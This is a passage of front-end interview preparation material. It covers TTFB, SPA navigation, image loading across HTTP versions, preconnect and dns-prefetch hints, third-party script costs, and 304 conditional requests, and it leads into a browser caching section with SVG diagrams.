**TTFB (Time To First Byte)** is the interval from starting the request to receiving the first response byte. It bundles: DNS + TCP + TLS (connection setup) + server processing + network transit.

It's *partly* a front-end problem:
- **Connection setup** you influence with `preconnect` and by minimizing origins.
- **Redirects** inflate it — each `301/302` is a whole extra round trip before real content. Kill redirect chains (e.g. `http→https→www` should be one hop).
- **Server processing** is backend/CDN territory — slow database queries, no edge caching. As FE you flag it but don't fix it directly.

Why it matters: TTFB is the floor under every other metric. **LCP** can't happen before the HTML arrives, which can't happen before TTFB. A 600ms TTFB is 600ms you can never recover with clever client-side code. Serving HTML from a CDN edge (SSG/ISR, cross-ref Rendering Strategies) or caching at the edge is the biggest TTFB lever.

### Q12. What happens on the network when a user navigates within a Single Page App versus a full page load?

**Full page load (or hard navigation):** the browser tears down the current document and runs the whole pipeline — DNS/TCP/TLS if a new origin, download HTML, parse, fetch all sub-resources (CSS/JS/images), build the render tree, paint. Everything re-downloads unless cached.

**SPA navigation (soft navigation):** no new document. JavaScript intercepts the click, calls `history.pushState` to update the URL without a request, and issues **only data requests** (`fetch('/api/...')`) for what the new view needs. The framework re-renders the changed DOM. No HTML/CSS/JS re-download, no full pipeline.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 256" role="img" aria-label="A full page load fetches a document and its assets, a single page app fetches only data" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">What a click costs on the network</text>
  <text x="98" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Full page load</text>
  <text x="302" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Navigation inside an SPA</text>
  <rect x="14" y="52" width="168" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="98.0" y="70.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">drop the old document</text>
  <rect x="14" y="94" width="168" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="98.0" y="112.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">download the HTML</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="98.0,80.0 98.0,87.0"/>
  <path d="M98.0,94.0L94.0,87.0L102.0,87.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="14" y="136" width="168" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="98.0" y="154.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">fetch CSS, JS, images</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="98.0,122.0 98.0,129.0"/>
  <path d="M98.0,136.0L94.0,129.0L102.0,129.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="14" y="178" width="168" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="98.0" y="196.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">build the page, paint</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="98.0,164.0 98.0,171.0"/>
  <path d="M98.0,178.0L94.0,171.0L102.0,171.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="218" y="52" width="168" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="302.0" y="70.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">pushState: no request</text>
  <rect x="218" y="94" width="168" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="302.0" y="112.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">fetch the JSON data</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="302.0,80.0 302.0,87.0"/>
  <path d="M302.0,94.0L298.0,87.0L306.0,87.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="218" y="136" width="168" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="302.0" y="154.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">update changed DOM</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="302.0,122.0 302.0,129.0"/>
  <path d="M302.0,136.0L298.0,129.0L306.0,129.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="302" y="186" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">CSS and JS are already here</text>
  <text x="200" y="231" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The price is paid up front:</text>
  <text x="200" y="248" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">the first load ships a bigger JS bundle.</text>
</svg>
```

Network implications:
- SPA nav is *fast after first load* — you already have the JS, you just fetch JSON. But the **first** load is heavier: you shipped a big JS bundle to enable client routing.
- The tradeoff is the classic CSR cost (cross-ref Rendering Strategies): slow first paint, fast subsequent navigation.
- You still pay for **data waterfalls** inside a soft navigation — if the new route fetches config then data then user, that's three serialized round trips the user watches as a spinner. Parallelize or prefetch on hover/intent.

### Q13. How would you speed up a page that loads 40 small images from your own server?

First, identify the protocol — the answer differs sharply.

**On HTTP/1.1**, 40 images against a ~6-connection cap means ~7 sequential batches; each batch waits on the slowest image. Fixes: fewer requests (CSS sprites or an image atlas), inline tiny icons as data URIs or SVG, lazy-load below-the-fold images so only the visible ones compete for connections.

**On HTTP/2/3**, all 40 multiplex over one connection, so request count is far less of a problem — the fix shifts to *bytes and priority*:
- **Lazy-load** off-screen images with `loading="lazy"` so they don't compete with critical content.
- **Right-size and modernize**: serve WebP/AVIF, use `srcset`/`sizes` so each device gets an appropriately scaled image instead of a desktop-sized one.
- **Prioritize the hero**: `fetchpriority="high"` on the LCP image, low on decorative ones.
- **Cache aggressively**: content-hashed filenames with `max-age` so repeat visits pay nothing.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 274" role="img" aria-label="Over HTTP/1.1 forty images take seven batches of six, over HTTP/2 they share one connection" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">40 small images from one server</text>
  <text x="14" y="40" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">HTTP/1.1: 6 connections, about 7 batches</text>
  <rect x="42" y="48" width="42" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="42" y="63" width="42" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="42" y="78" width="42" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="42" y="93" width="42" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="42" y="108" width="42" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="42" y="123" width="42" height="12" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <rect x="90" y="48" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="90" y="63" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="90" y="78" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="90" y="93" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="90" y="108" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="90" y="123" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="138" y="48" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="138" y="63" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="138" y="78" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="138" y="93" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="138" y="108" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="138" y="123" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="186" y="48" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="186" y="63" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="186" y="78" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="186" y="93" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="186" y="108" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="186" y="123" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="234" y="48" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="234" y="63" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="234" y="78" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="234" y="93" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="234" y="108" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="234" y="123" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="282" y="48" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="282" y="63" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="282" y="78" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="282" y="93" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="282" y="108" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="282" y="123" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="330" y="48" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="330" y="63" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="330" y="78" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="330" y="93" width="42" height="12" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="42.0,146.0 379.0,146.0"/>
  <path d="M386.0,146.0L379.0,150.0L379.0,142.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="386" y="161" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">time</text>
  <text x="42" y="161" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">each batch waits for its slowest image</text>
  <text x="14" y="188" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">HTTP/2 and 3: one connection, all 40 together</text>
  <rect x="42" y="196" width="330" height="36" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="50" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="66" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="82" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="98" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="114" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="130" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="146" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="162" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="178" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="194" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="210" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="226" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="242" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="258" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="274" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="290" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="306" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="322" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="338" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="354" y="201" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="50" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="66" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="82" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="98" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="114" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="130" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="146" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="162" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="178" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="194" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="210" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="226" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="242" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="258" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="274" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="290" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="306" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="322" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="338" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <rect x="354" y="215" width="11" height="11" fill="var(--accent)" fill-opacity="0.6"/>
  <text x="200" y="266" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">So on HTTP/2 the fix is bytes and priority, not sprites.</text>
</svg>
```

The senior move is naming the protocol first, then choosing the tactic — sprite-and-inline is H1 thinking; lazy-load-and-modern-formats is H2/H3 thinking.

### Q14. What is `preconnect` versus `dns-prefetch`, and when do you use each?

Both warm up a cross-origin connection *before* the browser would naturally need it, cutting handshake latency off the critical path.

- **`<link rel="dns-prefetch" href="//cdn.example.com">`** — resolves just the **DNS** for the origin. Cheap, low-risk, widely supported. Use it as a lightweight hint for origins you *might* hit (several third parties).
- **`<link rel="preconnect" href="https://cdn.example.com" crossorigin>`** — does the full **DNS + TCP + TLS** handshake. Much bigger win but more expensive, so reserve it for **critical** origins you're *certain* to use immediately (your API host, the CDN serving your LCP image, a fonts origin). Overusing preconnect wastes connections and can slow things down.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 256" role="img" aria-label="With no hint all handshakes happen on demand, dns-prefetch does DNS early, preconnect does DNS, TCP and TLS early" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">How much is done before you need it?</text>
  <text x="14" y="58" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">No hint</text>
  <rect x="176" y="64" width="42" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="197.0" y="81.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">DNS</text>
  <rect x="222" y="64" width="42" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="243.0" y="81.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">TCP</text>
  <rect x="268" y="64" width="42" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="289.0" y="81.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">TLS</text>
  <rect x="314" y="64" width="60" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="344.0" y="81.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">request</text>
  <text x="14" y="112" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">dns-prefetch</text>
  <rect x="122" y="118" width="42" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="143.0" y="135.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">DNS</text>
  <rect x="176" y="118" width="42" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="197.0" y="135.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">TCP</text>
  <rect x="222" y="118" width="42" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="243.0" y="135.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">TLS</text>
  <rect x="268" y="118" width="60" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="298.0" y="135.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">request</text>
  <text x="14" y="166" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">preconnect</text>
  <rect x="30" y="172" width="42" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="51.0" y="189.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">DNS</text>
  <rect x="76" y="172" width="42" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="97.0" y="189.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">TCP</text>
  <rect x="122" y="172" width="42" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="143.0" y="189.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">TLS</text>
  <rect x="176" y="172" width="60" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="206.0" y="189.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">request</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="172.0,34.0 172.0,208.0"/>
  <text x="178" y="42" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">resource needed</text>
  <text x="200" y="231" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">preconnect opens a whole connection, so keep it</text>
  <text x="200" y="248" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">for the 2 to 4 origins you are sure to use.</text>
</svg>
```

Rule of thumb: `preconnect` the 2–4 origins on your critical path; `dns-prefetch` the long tail. For same-origin assets neither is needed — you're already connected. Note the `crossorigin` attribute matters for fonts/CORS resources; omitting it opens a connection the actual request can't reuse.

### Q15. A third-party analytics script is slowing your page. What's happening on the network and how do you mitigate it?

The network cost of a third party is usually invisible until you read the waterfall:

- Each third-party origin is a **fresh DNS + TCP + TLS** bill — no connection reuse with your origin.
- A synchronous `<script src="analytics.com/a.js">` is **parser-blocking**: HTML parsing halts until it downloads and executes (cross-ref the browser's rendering-path topic).
- The script itself may fire more requests (beacons, additional scripts), extending the waterfall you don't control.

Mitigations, in order:
1. **`async` or `defer`** the script tag so it never blocks HTML parsing. Analytics almost always tolerates `async`.
2. **`preconnect`** to the analytics origin so when it does load, it skips the handshakes.
3. **Delay non-critical third parties** until after load/interaction (`requestIdleCallback`, or load on first user interaction) so they don't compete with your critical content for bandwidth and main-thread time.
4. **Self-host or proxy** where licensing allows, collapsing the extra origin into your own (reusing the connection).
5. **Budget and audit** — third parties are the top cause of surprise regressions; measure their real cost in the Network and Performance panels.

### Q16. Explain conditional requests and the 304 flow, and where they help versus where `max-age` is better.

A **conditional request** asks the server "has this changed since I last fetched it?" using a validator:

```http
GET /styles.css HTTP/1.1
If-None-Match: "abc123"
If-Modified-Since: Wed, 01 Jul 2026 10:00:00 GMT
```

The server compares the **ETag** (content hash) or last-modified date. If unchanged it replies:

```http
HTTP/1.1 304 Not Modified
```

— an **empty body**. The browser reuses its cached copy. You saved the *download* but still paid a full *round trip*.

Where 304/revalidation helps: assets that change occasionally and where staleness is unacceptable — the HTML shell, a config file, an API response with `Cache-Control: no-cache` (which means "store but always revalidate"). You get freshness with a cheap validation instead of a full re-download.

Where `max-age` is strictly better: **immutable, content-hashed static assets** (`app.a1b2c3.js`). With `Cache-Control: max-age=31536000, immutable` the browser doesn't even *ask* — zero round trips on repeat visits. A 304 still costs the RTT, so for assets that never change (because a change means a new filename), skip revalidation entirely. The design pattern: long `max-age` + content hashing for static assets, `no-cache`/revalidation for the HTML that points at them. Full treatment in Browser Caching.

## Browser Caching

### Summary

**What this topic covers**

The layered caches a browser uses to avoid re-fetching, re-parsing, and re-rendering — and how a front-end engineer controls them. Four caches stack up: the **HTTP cache** (governed by `Cache-Control`, `ETag`/`If-None-Match` → 304), split under the hood into **memory cache** (fast, per-session) and **disk cache** (persistent); the programmable **Service Worker cache** (you write the caching logic — cache-first, network-first, stale-while-revalidate, offline support); and the **back/forward cache (bfcache)** that snapshots a whole live page for instant back/forward navigation. Around these sits the strategy layer: **cache busting** via content-hash filenames, **cache invalidation** patterns, and how all of this collapses repeat-visit load time toward zero. The 15 questions here build on the caching headers introduced in HTTP & Networking — that topic is *when a request happens*, this one is *whether it happens at all*.

**Mental model**

Think of caching as a series of gates a request passes through, cheapest first. Before the browser touches the network it asks, in order: is there a fresh **HTTP cache** entry (`max-age` not expired)? → serve it, zero network. Is there a stale-but-validatable entry (has an `ETag`)? → send a conditional request, maybe get a cheap 304. Is a **Service Worker** installed that wants to answer? → it decides entirely in JS. Is this a back/forward navigation with a **bfcache** snapshot? → restore the frozen page instantly, no reload at all. Only if every gate misses does a full network fetch happen. Your job as a front-end engineer is to configure those gates so the *right* things are cached *aggressively* (immutable static assets: cache forever) and the *wrong* things aren't (HTML, user-specific data: revalidate or don't store). The master trick that makes "cache forever" safe is **content hashing**: put the content's fingerprint in its filename, so a change is a new URL and there's nothing to invalidate.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 330" role="img" aria-label="Three outcomes for a repeat request: a fresh hit stays in the browser, a 304 costs a round trip with no body, a new URL downloads in full" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">What a repeat request costs</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="10" y="42" width="96" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="58" y="60.1" text-anchor="middle">Browser</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="258" y="42" width="96" height="28" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="306" y="60.1" text-anchor="middle">Server</text>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="58,70 58,274"/>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="306,70 306,274"/>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="50" y="88" width="16" height="26" rx="3"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="76" y="98" text-anchor="start">Fresh: max-age not expired</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="76" y="114" text-anchor="start">served from cache, no network</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="10,132 390,132"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="58,160 296,160"/>
  <path fill="currentColor" fill-opacity=".8" d="M304,160L296,164.5L296,155.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="182" y="153" text-anchor="middle">Stale: If-None-Match + ETag</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="306,184 68,184"/>
  <path fill="currentColor" fill-opacity=".8" d="M60,184L68,179.5L68,188.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="182" y="178" text-anchor="middle">304, no body</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="314" y="168" text-anchor="start">one round</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="314" y="183" text-anchor="start">trip</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="10,202 390,202"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="58,230 296,230"/>
  <path fill="currentColor" fill-opacity=".8" d="M304,230L296,234.5L296,225.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="182" y="223" text-anchor="middle">New URL: app.[new hash].js</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="306,257 74,257"/>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="76" y="250" width="228" height="14" rx="2"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="76,257 68,257"/>
  <path fill="var(--accent)" d="M60,257L68,252.5L68,261.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="182" y="281" text-anchor="middle">200, full body</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="314" y="238" text-anchor="start">round trip</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="314" y="253" text-anchor="start">+ download</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="304" text-anchor="middle">Hashed files can stay fresh for good: a change is</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="319" text-anchor="middle">a new URL. The HTML that names them revalidates.</text>
</svg>
```

**Key terms**

- **HTTP cache** — the browser's built-in cache keyed by URL, controlled by response headers.
